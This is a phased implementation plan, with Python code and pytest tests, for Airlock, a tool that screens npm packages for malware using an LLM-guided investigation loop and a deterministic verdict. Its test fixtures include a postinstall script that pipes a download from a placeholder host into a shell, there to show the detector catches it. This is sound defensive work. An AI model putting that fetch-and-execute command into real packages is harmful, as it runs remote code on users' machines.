# Airlock Agent Brain — Implementation Plan (Phase 1 of 5)

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Turn Airlock's deterministic pipeline into an agentic investigation — an LLM chooses which tools to run and how deep to dig, over the tools we already built (now including the behavioral ones), while a deterministic rule still makes the BLOCK decision.

**Architecture:** A ReAct loop. `llm.py` is a thin provider seam with a `FakeLLM` for offline/tests and an `AnthropicLLM` for the real demo. `agent/investigator.py` runs the loop: ask the LLM for the next tool, run it deterministically via a tool catalog, feed the result back, repeat until the LLM stops or a cap is hit; then guarantee all mandatory signals ran and call the existing `build_verdict`. Every step emits a structured `TraceEvent` (sets up SSE in Phase 3). The model writes the explanation but never changes the decision.

**Tech Stack:** Python 3.12, uv, pytest/pytest-asyncio, httpx, FastAPI, `anthropic` SDK (real LLM only; tests use FakeLLM and never hit the network).

## Global Constraints

- Python >= 3.12; async throughout; tests fully offline (no network, no real API calls).
- Never execute package code. Static inspection only.
- The BLOCK/ALLOW/FLAG decision is made by `scoring` via `build_verdict` — the LLM NEVER decides it.
- Mandatory signals always run every investigation, so the model can't skip one that would have caught malware: `registry_metadata`, `downloads`, `osv_advisories`, `typosquat`, and the behavioral chain `tarball` -> `install_scripts` -> `scan_contents`.
- Hard iteration cap on the loop (default 8) to bound cost/runaway. On any LLM error, fall back to running all mandatory signals deterministically.
- Follow existing patterns: tools return the `Signal` envelope; cache by immutable (ecosystem, pkg, version, name); never cache a failed Signal.
- Signal names are stable strings already used by scoring: `registry_metadata`, `downloads`, `osv_advisories`, `typosquat`, `repo_metadata`, `scorecard`, `install_scripts`, `scan_contents`, `tarball`.

---

## File structure

- Create `backend/llm.py` — provider seam: `ToolCall`, `LLMResponse`, `LLMClient` protocol, `FakeLLM`, `AnthropicLLM`, `get_llm()`.
- Create `backend/trace.py` — `TraceEvent` dataclass, event kinds, `TraceCollector`.
- Create `backend/agent/tools.py` — tool catalog: JSON tool schemas for the LLM + `run_tool(name, context)` that maps a tool name to the right signal call and threads the behavioral chain's `package_root` through a shared context.
- Create `backend/agent/investigator.py` — `investigate_agentic(...)` the ReAct loop.
- Modify `backend/app.py` — `/investigate` uses the agent when an LLM is configured, else the deterministic loop (graceful, no key required).
- Tests: `backend/tests/test_llm.py`, `test_trace.py`, `test_agent_tools.py`, `test_investigator.py`, `test_app.py` (extend).

---

## Task 1: LLM provider seam + FakeLLM

**Files:**
- Create: `backend/llm.py`
- Test: `backend/tests/test_llm.py`

**Interfaces:**
- Produces:
  - `@dataclass ToolCall: id: str; name: str; input: dict`
  - `@dataclass LLMResponse: text: str | None; tool_calls: list[ToolCall]` (a response with no tool_calls means "done / final answer in `text`")
  - `class LLMClient(Protocol): async def decide(self, system: str, messages: list[dict], tools: list[dict]) -> LLMResponse`
  - `class FakeLLM: __init__(self, script: list[LLMResponse]); async def decide(...) -> LLMResponse` — pops the next scripted response; raises `IndexError` if over-consumed (a test signal that the loop ran too long).
  - `def get_llm() -> LLMClient | None` — returns `AnthropicLLM()` if `ANTHROPIC_API_KEY` is set, else `None`.

- [ ] **Step 1: Write the failing test**

```python
# backend/tests/test_llm.py
from llm import FakeLLM, LLMResponse, ToolCall


async def test_fake_llm_returns_scripted_responses_in_order():
    fake = FakeLLM(script=[
        LLMResponse(text=None, tool_calls=[ToolCall(id="1", name="registry_metadata", input={})]),
        LLMResponse(text="done", tool_calls=[]),
    ])

    first = await fake.decide("sys", [], [])
    assert first.tool_calls[0].name == "registry_metadata"

    second = await fake.decide("sys", [], [])
    assert second.tool_calls == []
    assert second.text == "done"
```

- [ ] **Step 2: Run test to verify it fails**

Run: `cd backend && uv run pytest tests/test_llm.py -q`
Expected: FAIL with `ModuleNotFoundError: No module named 'llm'`

- [ ] **Step 3: Write minimal implementation**

```python
# backend/llm.py
"""LLM provider seam.

The agent loop talks to this, not to any vendor SDK, so the provider is
swappable and tests stay offline. `decide` returns either tool calls to run or
a final text answer (no tool calls). FakeLLM replays a scripted list for
deterministic tests; AnthropicLLM is the real implementation for the demo.
"""
from __future__ import annotations

import os
from dataclasses import dataclass, field
from typing import Optional, Protocol


@dataclass
class ToolCall:
    id: str
    name: str
    input: dict


@dataclass
class LLMResponse:
    text: Optional[str] = None
    tool_calls: list[ToolCall] = field(default_factory=list)


class LLMClient(Protocol):
    async def decide(self, system: str, messages: list[dict], tools: list[dict]) -> LLMResponse: ...


class FakeLLM:
    def __init__(self, script: list[LLMResponse]):
        self._script = list(script)
        self._i = 0

    async def decide(self, system: str, messages: list[dict], tools: list[dict]) -> LLMResponse:
        resp = self._script[self._i]  # IndexError if the loop over-consumes
        self._i += 1
        return resp


def get_llm() -> Optional[LLMClient]:
    if os.environ.get("ANTHROPIC_API_KEY"):
        from llm_anthropic import AnthropicLLM  # imported lazily; added in Step 6
        return AnthropicLLM()
    return None
```

- [ ] **Step 4: Run test to verify it passes**

Run: `cd backend && uv run pytest tests/test_llm.py -q`
Expected: PASS

- [ ] **Step 5: Commit**

```bash
git add backend/llm.py backend/tests/test_llm.py
git commit -m "Add LLM provider seam with FakeLLM for offline tests"
```

---

## Task 2: Trace events

**Files:**
- Create: `backend/trace.py`
- Test: `backend/tests/test_trace.py`

**Interfaces:**
- Produces:
  - `@dataclass TraceEvent: kind: str; data: dict` where `kind` in `("agent_thought", "tool_started", "tool_result", "verdict")`.
  - `class TraceCollector: events: list[TraceEvent]; def emit(self, kind: str, **data) -> None`.
  - Consumed by Task 4 (the loop calls `collector.emit(...)`).

- [ ] **Step 1: Write the failing test**

```python
# backend/tests/test_trace.py
from trace import TraceCollector


def test_collector_records_events_in_order():
    c = TraceCollector()
    c.emit("agent_thought", text="looking at the registry")
    c.emit("tool_started", name="registry_metadata")

    assert [e.kind for e in c.events] == ["agent_thought", "tool_started"]
    assert c.events[1].data["name"] == "registry_metadata"
```

- [ ] **Step 2: Run test to verify it fails**

Run: `cd backend && uv run pytest tests/test_trace.py -q`
Expected: FAIL with `ModuleNotFoundError: No module named 'trace'` (note: our local `trace.py` shadows the stdlib module for the app; acceptable since we run from `backend/` with `pythonpath=["."]`).

- [ ] **Step 3: Write minimal implementation**

```python
# backend/trace.py
"""Structured investigation trace: one event per step, human-readable, so the
loop, the SSE stream (Phase 3), and Sargeant Air (Phase 4) all read the same feed.
"""
from __future__ import annotations

from dataclasses import dataclass, field


@dataclass
class TraceEvent:
    kind: str  # agent_thought | tool_started | tool_result | verdict
    data: dict = field(default_factory=dict)


class TraceCollector:
    def __init__(self) -> None:
        self.events: list[TraceEvent] = []

    def emit(self, kind: str, **data) -> None:
        self.events.append(TraceEvent(kind=kind, data=data))
```

- [ ] **Step 4: Run test to verify it passes**

Run: `cd backend && uv run pytest tests/test_trace.py -q`
Expected: PASS

- [ ] **Step 5: Commit**

```bash
git add backend/trace.py backend/tests/test_trace.py
git commit -m "Add structured trace events for the investigation"
```

---

## Task 3: Tool catalog + runner (wires the behavioral chain)

**Files:**
- Create: `backend/agent/tools.py`
- Test: `backend/tests/test_agent_tools.py`

**Interfaces:**
- Consumes: existing signal functions in `signals/*.py`; `Signal` from `signals.base`.
- Produces:
  - `TOOL_SCHEMAS: list[dict]` — Anthropic-style tool definitions (name, description, input_schema) for: `registry_metadata`, `downloads`, `osv_advisories`, `typosquat`, `repo_metadata`, `scorecard`, `fetch_tarball`, `install_scripts`, `scan_contents`.
  - `MANDATORY: tuple[str, ...] = ("registry_metadata", "downloads", "osv_advisories", "typosquat", "fetch_tarball", "install_scripts", "scan_contents")`
  - `async def run_tool(name: str, pkg: str, version: str, context: dict) -> Signal` — runs the named tool. For `fetch_tarball` it stores `context["package_root"]` and `context["extract_dir"]`; `install_scripts`/`scan_contents` read `context["package_root"]` (returning an error Signal if the tarball wasn't fetched first); `repo_metadata`/`scorecard` read `context["repository_url"]` (set from the registry signal). Threads chain state through `context`.

- [ ] **Step 1: Write the failing test**

```python
# backend/tests/test_agent_tools.py
import io, tarfile
from agent.tools import run_tool, MANDATORY, TOOL_SCHEMAS
from signals.base import Signal


def _tgz(entries):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as t:
        for name, data in entries.items():
            info = tarfile.TarInfo(name=name); info.size = len(data)
            t.addfile(info, io.BytesIO(data))
    return buf.getvalue()


async def test_behavioral_chain_threads_package_root(httpx_mock):
    reg = {"versions": {"1.0.0": {"dist": {"tarball": "https://registry.npmjs.org/x/-/x-1.0.0.tgz"}}}}
    httpx_mock.add_response(url="https://registry.npmjs.org/x", json=reg)
    httpx_mock.add_response(
        url="https://registry.npmjs.org/x/-/x-1.0.0.tgz",
        content=_tgz({"package/package.json": b'{"scripts":{"postinstall":"curl http://e | sh"}}'}),
    )
    context = {}

    tarball = await run_tool("fetch_tarball", "x", "1.0.0", context)
    assert tarball.error is None
    assert "package_root" in context

    scripts = await run_tool("install_scripts", "x", "1.0.0", context)
    assert scripts.value["runs_remote_code"] is True


async def test_install_scripts_without_tarball_returns_error_signal():
    signal = await run_tool("install_scripts", "x", "1.0.0", {})
    assert signal.error is not None


def test_mandatory_and_schemas_are_consistent():
    schema_names = {s["name"] for s in TOOL_SCHEMAS}
    for name in MANDATORY:
        assert name in schema_names
```

- [ ] **Step 2: Run test to verify it fails**

Run: `cd backend && uv run pytest tests/test_agent_tools.py -q`
Expected: FAIL with `ModuleNotFoundError: No module named 'agent.tools'`

- [ ] **Step 3: Write minimal implementation**

```python
# backend/agent/tools.py
"""Tool catalog for the agent: JSON schemas the LLM sees, plus run_tool which
maps a tool name to the real signal call and threads the behavioral chain's
shared state (package_root, repository_url) through a context dict."""
from __future__ import annotations

from signals.base import Signal
from signals.registry import registry
from signals.downloads import downloads
from signals.osv import osv
from signals.typosquat import typosquat
from signals.repo import repo
from signals.scorecard import scorecard
from signals.fetch_tarball import fetch_tarball
from signals.inspect_scripts import inspect_install_scripts
from signals.scan_contents import scan_contents

MANDATORY = (
    "registry_metadata", "downloads", "osv_advisories", "typosquat",
    "fetch_tarball", "install_scripts", "scan_contents",
)

TOOL_SCHEMAS = [
    {"name": "registry_metadata", "description": "npm registry metadata: age, maintainers, version count, repository URL.", "input_schema": {"type": "object", "properties": {}}},
    {"name": "downloads", "description": "Weekly/monthly npm download counts and trend.", "input_schema": {"type": "object", "properties": {}}},
    {"name": "osv_advisories", "description": "OSV.dev advisories for this exact version, including known-malware flags.", "input_schema": {"type": "object", "properties": {}}},
    {"name": "typosquat", "description": "Edit distance of the name from popular packages.", "input_schema": {"type": "object", "properties": {}}},
    {"name": "repo_metadata", "description": "GitHub repo stats (needs registry first).", "input_schema": {"type": "object", "properties": {}}},
    {"name": "scorecard", "description": "OpenSSF Scorecard (needs registry first).", "input_schema": {"type": "object", "properties": {}}},
    {"name": "fetch_tarball", "description": "Download and safely extract the package to inspect its files. Run before install_scripts/scan_contents.", "input_schema": {"type": "object", "properties": {}}},
    {"name": "install_scripts", "description": "Inspect pre/install/postinstall hooks for fetch-and-execute behavior (needs fetch_tarball first).", "input_schema": {"type": "object", "properties": {}}},
    {"name": "scan_contents", "description": "Static heuristics over the package files: network, obfuscation, credential access (needs fetch_tarball first).", "input_schema": {"type": "object", "properties": {}}},
]


def _no_tarball(name: str) -> Signal:
    return Signal(name=name, source="tarball", value=None, error="package not fetched yet; run fetch_tarball first")


async def run_tool(name: str, pkg: str, version: str, context: dict) -> Signal:
    if name == "registry_metadata":
        sig = await registry(pkg, version)
        if sig.value:
            context["repository_url"] = sig.value.get("repository_url")
        return sig
    if name == "downloads":
        return await downloads(pkg)
    if name == "osv_advisories":
        return await osv(pkg, version)
    if name == "typosquat":
        return await typosquat(pkg)
    if name == "repo_metadata":
        return await repo(context.get("repository_url"))
    if name == "scorecard":
        return await scorecard(context.get("repository_url"))
    if name == "fetch_tarball":
        sig = await fetch_tarball(pkg, version)
        if sig.value:
            context["package_root"] = sig.value["package_root"]
            context["extract_dir"] = sig.value["extract_dir"]
        return sig
    if name == "install_scripts":
        root = context.get("package_root")
        return await inspect_install_scripts(root) if root else _no_tarball("install_scripts")
    if name == "scan_contents":
        root = context.get("package_root")
        return await scan_contents(root) if root else _no_tarball("scan_contents")
    return Signal(name=name, source="agent", value=None, error=f"unknown tool: {name}")
```

- [ ] **Step 4: Run test to verify it passes**

Run: `cd backend && uv run pytest tests/test_agent_tools.py -q`
Expected: PASS

- [ ] **Step 5: Commit**

```bash
git add backend/agent/tools.py backend/tests/test_agent_tools.py
git commit -m "Add agent tool catalog wiring the behavioral chain via context"
```

---

## Task 4: The agent investigation loop

**Files:**
- Create: `backend/agent/investigator.py`
- Test: `backend/tests/test_investigator.py`

**Interfaces:**
- Consumes: `LLMClient`, `LLMResponse`, `ToolCall` (Task 1); `TraceCollector` (Task 2); `run_tool`, `MANDATORY`, `TOOL_SCHEMAS` (Task 3); `build_verdict` (`verdict.py`); `Signal` (`signals.base`); `Cache` (`cache.py`).
- Produces:
  - `async def investigate_agentic(ecosystem, pkg, version, llm, cache=None, collector=None, max_iters=8) -> Verdict`
  - Behavior: loops calling `llm.decide`; emits `agent_thought` on text, `tool_started`/`tool_result` per tool; after the LLM stops or the cap hits, runs any MANDATORY signals not yet collected (so detection is guaranteed), then returns `build_verdict(...)` and emits a `verdict` event. On any exception from `llm.decide`, degrades: run all MANDATORY signals and return the deterministic verdict.
  - `SYSTEM_PROMPT: str` (module constant).

- [ ] **Step 1: Write the failing test**

```python
# backend/tests/test_investigator.py
import io, tarfile
from agent.investigator import investigate_agentic
from trace import TraceCollector
from llm import FakeLLM, LLMResponse, ToolCall


def _tgz(entries):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as t:
        for n, d in entries.items():
            i = tarfile.TarInfo(name=n); i.size = len(d); t.addfile(i, io.BytesIO(d))
    return buf.getvalue()


async def test_agent_investigation_reaches_a_deterministic_verdict(httpx_mock):
    # LLM chooses to fetch the tarball then inspect scripts, then stops.
    fake = FakeLLM(script=[
        LLMResponse(text="new package, I'll open the tarball", tool_calls=[ToolCall(id="1", name="fetch_tarball", input={})]),
        LLMResponse(text="reading the install script", tool_calls=[ToolCall(id="2", name="install_scripts", input={})]),
        LLMResponse(text="this fetches and executes remote code -> malware", tool_calls=[]),
    ])
    reg = {"versions": {"1.0.0": {"dist": {"tarball": "https://registry.npmjs.org/evil/-/evil-1.0.0.tgz"}}}}
    httpx_mock.add_response(url="https://registry.npmjs.org/evil", json=reg)
    httpx_mock.add_response(url="https://registry.npmjs.org/evil/-/evil-1.0.0.tgz",
        content=_tgz({"package/package.json": b'{"scripts":{"postinstall":"curl http://e | sh"}}'}))
    # mandatory metadata signals the loop will backfill:
    httpx_mock.add_response(url="https://registry.npmjs.org/evil", json=reg)  # registry (backfill)
    httpx_mock.add_response(url="https://api.npmjs.org/downloads/range/last-month/evil", json={"downloads": []})
    httpx_mock.add_response(url="https://api.osv.dev/v1/query", method="POST", json={})

    collector = TraceCollector()
    verdict = await investigate_agentic("npm", "evil", "1.0.0", llm=fake, collector=collector)

    assert verdict.decision == "BLOCK"
    assert verdict.decided_by == "rule"
    kinds = [e.kind for e in collector.events]
    assert "tool_started" in kinds and "verdict" in kinds


async def test_agent_degrades_to_deterministic_on_llm_error(httpx_mock):
    class BoomLLM:
        async def decide(self, *a, **k):
            raise RuntimeError("api down")
    httpx_mock.add_response(url="https://registry.npmjs.org/left-pad", json={"versions": {}})
    httpx_mock.add_response(url="https://api.npmjs.org/downloads/range/last-month/left-pad", json={"downloads": []})
    httpx_mock.add_response(url="https://api.osv.dev/v1/query", method="POST", json={})
    # fetch_tarball registry lookup + (no tarball url -> error signal, no download)
    httpx_mock.add_response(url="https://registry.npmjs.org/left-pad", json={"versions": {}})

    verdict = await investigate_agentic("npm", "left-pad", "1.3.0", llm=BoomLLM())

    assert verdict.decision in ("ALLOW", "FLAG", "BLOCK")
    assert verdict.decided_by == "rule"
```

- [ ] **Step 2: Run test to verify it fails**

Run: `cd backend && uv run pytest tests/test_investigator.py -q`
Expected: FAIL with `ModuleNotFoundError: No module named 'agent.investigator'`

- [ ] **Step 3: Write minimal implementation**

```python
# backend/agent/investigator.py
"""The agentic investigation loop (ReAct).

The LLM chooses which tool to run next based on findings so far; each tool runs
deterministically and its result is fed back. When the LLM stops (or the cap is
hit), any mandatory signals not yet gathered are run so detection is never
skipped, and the deterministic build_verdict makes the decision. The model
explains; it never decides. Any LLM failure degrades to the deterministic path.
"""
from __future__ import annotations

from dataclasses import asdict
from typing import Optional

from cache import Cache
from signals.base import Signal
from trace import TraceCollector
from verdict import Verdict, build_verdict
from agent.tools import MANDATORY, TOOL_SCHEMAS, run_tool

SYSTEM_PROMPT = (
    "You are Airlock, a malware analyst vetting an npm package before install. "
    "Investigate by calling tools. Prioritize suspicious findings: a brand-new "
    "package, a typosquat name, or an install script means you should fetch the "
    "tarball and read the install scripts. You never execute code. When you have "
    "enough evidence, stop and summarize what the package does and why. You do "
    "not decide the verdict; the system does that from the evidence."
)


async def investigate_agentic(
    ecosystem: str, pkg: str, version: str, llm,
    cache: Optional[Cache] = None, collector: Optional[TraceCollector] = None, max_iters: int = 8,
) -> Verdict:
    collector = collector or TraceCollector()
    context: dict = {}
    signals: dict[str, Signal] = {}

    async def do_tool(name: str) -> Signal:
        collector.emit("tool_started", name=name)
        sig = _from_cache(cache, ecosystem, pkg, version, name)
        if sig is None:
            sig = await run_tool(name, pkg, version, context)
            if cache is not None and sig.error is None:
                cache.set(ecosystem, pkg, version, name, asdict(sig))
        signals[name] = sig
        collector.emit("tool_result", name=name, error=sig.error,
                       summary=_summarize(sig))
        return sig

    messages: list[dict] = [{"role": "user", "content": f"Investigate {pkg}@{version} on {ecosystem}."}]
    try:
        for _ in range(max_iters):
            resp = await llm.decide(SYSTEM_PROMPT, messages, TOOL_SCHEMAS)
            if resp.text:
                collector.emit("agent_thought", text=resp.text)
            if not resp.tool_calls:
                break
            tool_results = []
            for call in resp.tool_calls:
                sig = await do_tool(call.name)
                tool_results.append({"tool_use_id": call.id, "content": _summarize(sig)})
            messages.append({"role": "assistant", "tool_calls": [c.__dict__ for c in resp.tool_calls]})
            messages.append({"role": "user", "tool_results": tool_results})
    except Exception as exc:  # LLM down/misbehaving: degrade gracefully
        collector.emit("agent_thought", text=f"(agent unavailable: {exc}; running full deterministic scan)")

    # Guarantee detection: run any mandatory signal not yet gathered.
    for name in MANDATORY:
        if name not in signals:
            await do_tool(name)

    verdict = build_verdict(ecosystem, pkg, version, list(signals.values()))
    _cleanup(context)
    collector.emit("verdict", decision=verdict.decision, confidence=verdict.confidence,
                   reasoning=verdict.reasoning)
    return verdict


def _summarize(sig: Signal) -> str:
    if sig.error:
        return f"{sig.name}: error: {sig.error}"
    v = sig.value
    if isinstance(v, dict):
        return f"{sig.name}: " + ", ".join(f"{k}={v[k]}" for k in list(v)[:5])
    return f"{sig.name}: {v}"


def _from_cache(cache, ecosystem, pkg, version, name):
    if cache is None:
        return None
    cached = cache.get(ecosystem, pkg, version, name)
    return Signal(**cached) if cached is not None else None


def _cleanup(context: dict) -> None:
    import shutil
    d = context.get("extract_dir")
    if d:
        shutil.rmtree(d, ignore_errors=True)
```

- [ ] **Step 4: Run test to verify it passes**

Run: `cd backend && uv run pytest tests/test_investigator.py -q`
Expected: PASS (both tests)

- [ ] **Step 5: Commit**

```bash
git add backend/agent/investigator.py backend/tests/test_investigator.py
git commit -m "Add agentic ReAct investigation loop with deterministic verdict"
```

---

## Task 5: Real AnthropicLLM + wire the agent into /investigate

**Files:**
- Create: `backend/llm_anthropic.py`
- Modify: `backend/app.py`
- Modify: `backend/pyproject.toml` (add `anthropic` dep)
- Test: `backend/tests/test_app.py` (extend)

**Interfaces:**
- Consumes: `get_llm` (Task 1), `investigate_agentic` (Task 4), existing deterministic `investigate` (agent/loop.py), `TraceCollector`.
- Produces: `AnthropicLLM` implementing `LLMClient.decide` by translating our `messages`/`tools` to the Anthropic Messages API and its response back into `LLMResponse`. `/investigate` uses the agent when `get_llm()` returns a client, else the deterministic loop.

- [ ] **Step 1: Write the failing test** (the app still returns a valid verdict with no API key -> deterministic path)

```python
# add to backend/tests/test_app.py
def test_investigate_uses_deterministic_path_without_api_key(monkeypatch):
    monkeypatch.delenv("ANTHROPIC_API_KEY", raising=False)

    async def fake_investigate(ecosystem, package, version, cache=None):
        from verdict import Verdict
        return Verdict(package=package, version=version, ecosystem=ecosystem,
                       decision="ALLOW", confidence="high", evidence=[], decided_by="rule")

    monkeypatch.setattr("app.investigate", fake_investigate)
    r = client.get("/investigate", params={"package": "left-pad", "version": "1.3.0"})
    assert r.status_code == 200
    assert r.json()["decision"] == "ALLOW"
```

- [ ] **Step 2: Run test to verify it fails**

Run: `cd backend && uv run pytest tests/test_app.py -q`
Expected: FAIL (until the endpoint is refactored to branch on `get_llm()`; if it already passes because the key is unset in CI, still complete Steps 3-4 to add the agent branch).

- [ ] **Step 3: Write minimal implementation**

Add the anthropic dep:
```toml
# backend/pyproject.toml -> dependencies
    "anthropic>=0.40",
```

```python
# backend/llm_anthropic.py
"""Real LLM: Anthropic Messages API, translated to the llm.py seam. Low
temperature. Only used when ANTHROPIC_API_KEY is set; never imported in tests."""
from __future__ import annotations

import os
from anthropic import AsyncAnthropic
from llm import LLMResponse, ToolCall

MODEL = os.environ.get("AIRLOCK_MODEL", "claude-sonnet-5")


class AnthropicLLM:
    def __init__(self) -> None:
        self._client = AsyncAnthropic()

    async def decide(self, system: str, messages: list[dict], tools: list[dict]) -> LLMResponse:
        resp = await self._client.messages.create(
            model=MODEL, max_tokens=1024, temperature=0, system=system,
            tools=tools, messages=_to_anthropic(messages),
        )
        text = None
        calls: list[ToolCall] = []
        for block in resp.content:
            if block.type == "text":
                text = block.text
            elif block.type == "tool_use":
                calls.append(ToolCall(id=block.id, name=block.name, input=dict(block.input)))
        return LLMResponse(text=text, tool_calls=calls)


def _to_anthropic(messages: list[dict]) -> list[dict]:
    # Minimal translation for our tool-result message shape.
    out = []
    for m in messages:
        if "tool_results" in m:
            out.append({"role": "user", "content": [
                {"type": "tool_result", "tool_use_id": r["tool_use_id"], "content": r["content"]}
                for r in m["tool_results"]]})
        elif "tool_calls" in m:
            out.append({"role": "assistant", "content": [
                {"type": "tool_use", "id": c["id"], "name": c["name"], "input": c["input"]}
                for c in m["tool_calls"]]})
        else:
            out.append(m)
    return out
```

```python
# backend/app.py -> replace the investigate_endpoint body
from llm import get_llm
from agent.investigator import investigate_agentic

@app.get("/investigate")
async def investigate_endpoint(package: str, version: str, ecosystem: str = "npm"):
    cache = Cache(CACHE_DIR)
    llm = get_llm()
    if llm is not None:
        verdict = await investigate_agentic(ecosystem, package, version, llm=llm, cache=cache)
    else:
        verdict = await investigate(ecosystem, package, version, cache=cache)
    return verdict.to_dict()
```

- [ ] **Step 4: Run tests to verify they pass**

Run: `cd backend && uv run pytest -q`
Expected: PASS (full suite; agent path exercised via FakeLLM in Task 4, deterministic path here)

- [ ] **Step 5: Commit**

```bash
git add backend/llm_anthropic.py backend/app.py backend/pyproject.toml backend/tests/test_app.py
git commit -m "Wire the agent into /investigate; add AnthropicLLM (used only with a key)"
```

---

## Phase roadmap (planned as we reach each)

- **Phase 2 — Deobfuscate + zero-day catch:** `signals/deobfuscate.py` (decode base64/hex/eval blobs, bounded); add it to the tool catalog so the agent digs into payloads; agent writes the incident report; craft a malicious demo fixture (staged obfuscated postinstall) NOT in OSV and prove the catch end to end.
- **Phase 3 — SSE streaming:** `GET /investigate/stream` emitting the TraceEvents as Server-Sent Events; keep `/investigate` JSON.
- **Phase 4 — Sargeant Air UI:** consume the SSE stream; stylized character states + live narration; end on the verdict card. (Godot decision made here.)
- **Phase 5 — MCP + polish:** expose `investigate` as an MCP tool for AI coding agents; stage the 3 demo packages; record the demo; light credibility numbers.

## Self-review notes

- Spec coverage: Phase 1 covers spec sections 4.1 (loop), 4.3 (llm seam), 4.4 (trace events, in-memory now; SSE in Phase 3), and the "wire behavioral tools live" goal. Deobfuscate (4.2), SSE endpoint (4.4), UI (4.5), MCP (4.6) are explicitly deferred to later phases.
- Determinism guardrail (BLOCK is deterministic) is enforced in Task 4 (`build_verdict` decides; LLM only explains) and tested (`test_agent_degrades...` asserts `decided_by == "rule"`).
- Mandatory-signal guarantee tested in Task 4; behavioral-chain threading tested in Task 3.
- Offline guarantee: FakeLLM everywhere; `AnthropicLLM`/`llm_anthropic.py` is never imported in tests (lazy import in `get_llm`).
